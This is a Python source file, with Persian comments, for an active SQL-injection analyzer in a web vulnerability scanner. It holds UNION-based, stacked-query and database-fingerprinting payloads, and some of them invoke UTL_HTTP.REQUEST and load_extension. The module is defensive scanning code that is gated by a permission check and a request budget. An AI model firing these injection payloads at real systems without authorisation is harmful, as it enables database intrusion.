"""
آنالایزر SQL Injection — UNION-based، Stacked queries و تشخیص نوع دیتابیس (فعال) — CWE-89.

روش UNION: با تعداد ستون‌های ۱ تا ۳، یک نشانگر متنی در SELECT دوم قرار می‌گیرد؛
اگر نشانگر در پاسخ ظاهر شد → قطعی (مهاجم می‌تواند داده‌ی جدول‌های دیگر را در صفحه ببیند).
Stacked: «; SELECT '<marker>'--» → نشانگر در پاسخ → قطعی (اجرای چند کوئری).
Fingerprint: از متن خطای پاسخ با payloadهای مخصوص هر دیتابیس نوع آن تشخیص داده می‌شود.
"""

from __future__ import annotations

import logging

from analyzers.base import (
    BaseAnalyzer,
    Confidence,
    EvidenceResult,
    FindingResult,
    ScanContext,
    ScanPhase,
    Severity,
)
from analyzers.sqli import ERROR_RE
from core.finding_factory import make_finding
from core.probe_utils import (
    MAX_REQUESTS,
    active_allowed,
    body_of,
    describe_request,
    fetch_target,
    has_testable_input,
    iter_targets,
    profile_name,
)

logger = logging.getLogger("shadowscan.analyzers.sqli_union")

UNION_MARKER = "SHSUNION7f"
STACKED_MARKER = "SHSSTACK9c"
UNION_PAYLOADS = (
    f"' UNION SELECT '{UNION_MARKER}'--",
    f"' UNION SELECT '{UNION_MARKER}',NULL--",
    f"' UNION SELECT '{UNION_MARKER}',NULL,NULL--",
    f"1 UNION SELECT '{UNION_MARKER}'--",
    f"1) UNION SELECT '{UNION_MARKER}'--",
    f"1' UNION SELECT '{UNION_MARKER}'#",
)
STACKED_PAYLOADS = (f"'; SELECT '{STACKED_MARKER}'--", f"1; SELECT '{STACKED_MARKER}'")
FINGERPRINT_PAYLOADS = {
    "MySQL": ("' ANDExtractValue(1,CONCAT(0x5a,(SELECT version())))--", "' AND 1=CAST(version() AS INT)--"),
    "PostgreSQL": ("' AND 1=CAST(version() AS INT)--", "' AND 1::int=1::text--"),
    "SQL Server": ("' AND 1=CONVERT(INT,@@version)--", "' AND 1=(SELECT TOP 1 name FROM sysobjects)--"),
    "Oracle": ("' AND 1=CAST(banner AS INT) FROM v$version--", "' AND 1=UTL_HTTP.REQUEST('http://x')--"),
    "SQLite": ("' AND 1=CAST(sqlite_version() AS INT)--", "' AND 1=load_extension('x')--"),
}
FINGERPRINT_SIGNATURES = {
    "MySQL": ("mysql", "mysqli", "syntax to use near", "you have an error in your sql syntax"),
    "PostgreSQL": ("pg::", "psycopg", "postgres", "syntax error at or near", "invalid input syntax for type"),
    "SQL Server": ("microsoft ole db", "sql server", "incorrect syntax near", "unclosed quotation mark after the character"),
    "Oracle": ("ora-", "oracle", "v$version"),
    "SQLite": ("sqlite3", "sqlite error", "sqlite_", "no such function"),
}
MAX_TARGETS = 5


def fingerprint(body: str) -> str:
    lowered = (body or "").lower()
    for name, signatures in FINGERPRINT_SIGNATURES.items():
        if any(sig in lowered for sig in signatures):
            return name
    return ""


class SqlUnionAnalyzer(BaseAnalyzer):
    name = "sqli_union"
    description = "SQL Injection با UNION، اجرای چند کوئری (stacked) و تشخیص نوع دیتابیس (CWE-89)"
    phase = ScanPhase.VULN_TESTING
    category = "sqli"

    async def should_run(self, context: ScanContext) -> bool:
        return bool(self.enabled and has_testable_input(context))

    async def analyze(
        self,
        target_url: str,
        context: ScanContext,
        session,
    ) -> list[FindingResult]:
        if not active_allowed(session):
            logger.info("sqli_union: پروفایل «%s» اجازه تست فعال ندارد؛ بررسی انجام نشد.", profile_name(session))
            return []

        findings: list[FindingResult] = []
        budget = MAX_REQUESTS

        for target in iter_targets(context, max_urls=10)[:MAX_TARGETS]:
            if budget <= 1:
                return findings
            try:
                baseline = await fetch_target(session, target, None)
                budget -= 1
            except Exception:
                continue
            base_body = body_of(baseline)

            # ── UNION ──
            for payload in UNION_PAYLOADS:
                if budget <= 0:
                    break
                try:
                    response = await fetch_target(session, target, payload)
                    budget -= 1
                except Exception:
                    continue
                body = body_of(response)
                if UNION_MARKER in body and UNION_MARKER not in base_body:
                    findings.append(self._finding(target_url, target, payload, "UNION-based", "نشانگر تزریق‌شده در SELECT دوم در پاسخ ظاهر شد؛ مهاجم می‌تواند داده‌ی جدول‌های دیگر را بخواند.", fingerprint(body)))
                    break
                if ERROR_RE.search(body) and not ERROR_RE.search(base_body):
                    dbms = fingerprint(body)
                    if dbms:
                        findings.append(self._info(target_url, target, f"نوع دیتابیس از متن خطا تشخیص داده شد: {dbms}", payload))
                    break

            if any(f.location == target["url"] for f in findings):
                continue

            # ── Stacked ──
            for payload in STACKED_PAYLOADS:
                if budget <= 0:
                    break
                try:
                    response = await fetch_target(session, target, payload)
                    budget -= 1
                except Exception:
                    continue
                body = body_of(response)
                if STACKED_MARKER in body and STACKED_MARKER not in base_body:
                    findings.append(self._finding(target_url, target, payload, "Stacked queries", "سرور اجازه می‌دهد بعد از کوئری اصلی کوئری دیگری هم اجرا شود (نشانگر SELECT دوم برگشت).", fingerprint(body)))
                    break

        return findings

    def _finding(self, target_url, target, payload, kind, observation, dbms) -> FindingResult:
        extra = {"dbms": dbms} if dbms else {}
        return make_finding(
            title=f"SQL Injection ({kind}) در پارامتر «{target['param']}» ({target['method']})",
            category="sqli",
            location=target["url"],
            target=target_url,
            description=f"{observation} روش: {kind}." + (f" دیتابیس: {dbms}." if dbms else ""),
            cwe_id="CWE-89",
            severity=Severity.CRITICAL,
            confidence=Confidence.CERTAIN,
            parameter=target["param"],
            http_method=target["method"],
            evidence_summary=f"{kind}: {observation[:120]}",
            poc_payload=payload,
            evidence=[
                EvidenceResult(ev_type="request", title="درخواست تست", request_data=describe_request(target, payload), payload=payload),
                EvidenceResult(ev_type="response", title="مشاهده", response_data=observation, extra_data=extra),
            ],
        )

    def _info(self, target_url, target, observation, payload) -> FindingResult:
        return make_finding(
            title=f"نوع دیتابیس لو رفت ({target['param']})",
            category="sqli",
            location=target["url"],
            target=target_url,
            description=observation + " (اطلاعات محیط؛ به مهاجم برای انتخاب payload کمک می‌کند).",
            cwe_id="CWE-200",
            severity=Severity.INFO,
            confidence=Confidence.FIRM,
            parameter=target["param"],
            http_method=target["method"],
            evidence_summary=observation[:200],
            include_poc=False,
            evidence=[EvidenceResult(ev_type="request", title="درخواست تست", request_data=describe_request(target, payload), payload=payload)],
        )
